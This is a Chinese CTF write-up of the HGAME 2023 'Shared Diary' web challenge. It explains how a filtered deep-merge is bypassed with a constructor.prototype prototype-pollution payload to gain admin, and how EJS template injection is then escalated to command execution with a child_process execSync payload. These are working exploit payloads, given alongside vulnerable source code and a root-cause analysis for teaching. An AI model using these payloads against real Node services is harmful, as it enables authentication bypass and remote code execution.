---
date: 2026-12-09
slug: hgame2023-shared-diary
categories:
  - 原型链污染
  - Web
---

# [HGAME 2023] Shared Diary — Writeup

> **题目类型**：Web — 原型链污染（Prototype Pollution）+ EJS 模板注入
>
> **题目地址**：`https://www.nssctf.cn/problem/3527`（动态实例 `http://node4.anna.nssnode.cn:22056/`，已过期）
>
> **Flag**：`NSSCTF{N0tice_prototype_pollution&&EJS_server_template_injection}`

---

## 题目概述

一个在线共享日记本：先登录，登录后能写日记，日记内容会显示在页面上。

源码里有两处和安全直接相关的东西：

1. `/login` 里把 `req.body` 深度合并进 `data` 的 `merge()`，作者还专门写了注释和 `throw` 想拦住原型链污染；
2. `/` 里用 `ejs.render()` 把用户提交的日记当模板渲染。

两条漏洞串起来：先用原型链污染绕过密码进后台，再用日记的 EJS 模板注入执行命令。

---

## 解题过程

### Step 1：读源码，找入口

登录逻辑只有一段：

```js
app.all("/login", (req, res) => {
    if (req.method == 'POST') {
        let data = {};
        try {
            merge(data, req.body)
        } catch (e) {
            return res.render("login", {message: "Don't pollution my shared diary!"})
        }
        req.session.data = data

        let user = {};
        user.password = req.body.password;
        if (user.password === "testpassword") {
            user.role = 'admin'
        }
        if (user.role === 'admin') {
            req.session.role = 'admin'
            return res.redirect('/')
        }
    }
})
```

`merge(data, req.body)` 把整个请求体递归合并进 `data`，`catch` 只在 merge 抛异常时触发——**只要 merge 不抛，提交的任意键值都会进对象树**。

再往下看，判权的对象是新建的 `user = {}`，它自己没有 `role`。这就是落点：读到 `admin` 只能来自原型链。

据此判断：入口是 `POST /login` 的 JSON body，目标是把 `role` 写到 `Object.prototype` 上。

### Step 2：先按直觉发 `__proto__`——被拦

merge 的第一行就是拦截：

```js
if (key === '__proto__') {
    throw new Error("Detected Prototype Pollution")
}
```

![源码里的 merge 与 __proto__ 拦截](../../assets/images/hgame2023-shared-diary/01-merge-code.png)

发一个最直白的 payload：

```json
{"username":"1","password":"1","__proto__":{"role":"admin"}}
```

返回页面里出现红字：

```text
Don't pollution my shared diary!
```

判断：merge 抛异常了，`__proto__` 这个字符串确实被拦死，走正门进不去。

### Step 3：换 `constructor.prototype`——进去

`__proto__` 只是访问原型的一个“门牌号”，`constructor.prototype` 指向的是同一间房：`({}).constructor` 是 `Object` 函数，`Object.prototype` 就是全局原型。

关键在于 merge 里的判断用的是 `in`：

```js
if (key in source && key in target) {
    merge(target[key], source[key])
}
```

`in` 会查整条原型链，所以 `'constructor' in {}` 是 `true`。递归的目标于是从 `data` 变成了 `Object` 函数，再变成 `Object.prototype`：

```json
{
  "username": "1",
  "password": "1",
  "constructor": {
    "prototype": {
      "role": "admin"
    }
  }
}
```

![构造的 payload](../../assets/images/hgame2023-shared-diary/02-payload-json.png)

用 `Content-Type: application/json` 发出去，响应 302 跳到 `/`，页面变成：

```text
Hello 1!
[ Input Your Secret Diary ]
```

判断：`user.role` 读到了 `Object.prototype.role`，鉴权通过。密码填的是 `1`，`testpassword` 分支根本没走。

### Step 4：确认日记是“显示”还是“执行”

进后台后写一条日记：

```text
<%= 7*7 %>
```

页面显示：

```html
<h1><div>49</div></h1>
```

判断：日记不是被转义后显示，而是先拼进 `<div>...</div>` 再交给 `ejs.render()`，模板标签被执行，SSTI 成立。

### Step 5：用模板注入读 flag

把日记换成命令执行：

```text
<%= global.process.mainModule.constructor._load('child_process').execSync('cat /flag') %>
```

提交后页面返回：

```text
NSSCTF{N0tice_prototype_pollution&&EJS_server_template_injection}
```

判断：`global.process.mainModule` 是 Node 的主模块，`mainModule.constructor` 是 `Module` 构造函数，`_load()` 等价于 `require()`，所以能加载 `child_process` 执行系统命令。

### Step 6：踩坑——污染之后不能再登一次

拿到会话后想再发一次 `/login` 验证别的 payload，结果从此所有登录请求都返回：

```text
Don't pollution my shared diary!
```

原因是污染进去的 `role` 在 `Object.prototype` 上是**可枚举**的。下次 merge 时 `for (let key in source)` 遍历 `req.body`，会把继承来的 `role` 也枚举出来；`'role' in target` 又成立，于是执行 `merge('admin', 'admin')`。字符串也是对象，`'0' in 'admin'` 同样成立，就变成 `merge('a','a')` 一路递归到栈溢出，异常被 catch 捕获，页面统一显示这句话。

判断：**污染是进程级的、永久的**，改不回来。要么一次把 payload 发完，要么重启实例。这个坑正好也是“原型链污染很危险”的实证。

---

## 解题思路总结

```text
读源码 → 入口在 POST /login 的 merge(data, req.body)
  → 先发 __proto__：被 throw 拦下
    → 换 constructor.prototype：in 查原型链，递归进 Object.prototype
      → role=admin 被 user.role 继承，绕过密码进后台
        → 日记 <%= 7*7 %> 显示 49，确认是 EJS 模板执行
          → 换 execSync('cat /flag') 拿到 flag
```

### 漏洞原理

**1. 为什么 `__proto__` 被拦了还能污染**

`obj.__proto__` 和 `obj.constructor.prototype` 指向同一个对象。merge 只按字符串比较 key，拦住前者，后者照样能走到 `Object.prototype`：

```text
key = constructor   target = data({})            'constructor' in {} → true
  key = prototype   target = Object（构造函数）   'prototype' in Object → true
    key = role      target = Object.prototype      'role' in Object.prototype → false
      → Object.prototype.role = 'admin'
```

真正的分界线是 `in` 和 `hasOwnProperty` 的区别：

| 写法 | `'constructor' in {}` | 合并目标 |
| --- | --- | --- |
| `key in target`（本题） | `true` | `Object` → `Object.prototype`，全局污染 |
| `target.hasOwnProperty(key)` | `false` | `data.constructor`，只改自己 |

**2. 为什么 `user.role` 会变成 admin**

`let user = {}` 没有自己的 `role`，读属性时沿原型链向上找。`Object.prototype` 上有 `role='admin'`，所以 `user.role === 'admin'` 成立——鉴权判断读的是“继承来的身份”。

**3. 为什么日记能执行命令**

```js
let diary = ejs.render(`<div>${req.body.diary}</div>`)
```

用户输入被拼进模板字符串再编译，`<%= %>` 里的 JS 在服务端执行。这是模板注入，不是 XSS：代码跑在 Node 进程里。

**4. 为什么第二次登录会炸**

见 Step 6：`for...in` 会枚举继承属性，污染后的 `role` 让 merge 递归自己，直到栈溢出。

### 关键知识点

| 知识点 | 说明 |
| --- | --- |
| 深合并入口 | `merge(data, req.body)` 把整个 body 递归写进对象树 |
| `__proto__` 与 `constructor.prototype` | 指向同一个原型对象，只拦字符串等于没拦 |
| `in` 与 `hasOwnProperty` | `in` 查整条原型链，`hasOwnProperty` 只看自身 |
| 原型链读取 | `user = {}` 没有自己的属性时，会读到 `Object.prototype` 上的 |
| 污染持久性 | 服务端污染跟进程同生共死，刷新/换请求都不会消失 |
| EJS 模板注入 | `ejs.render()` 拼接用户输入，`<%= %>` 直接执行 JS |
| 从 SSTI 到 RCE | `process.mainModule.constructor._load('child_process')` 等价 require |
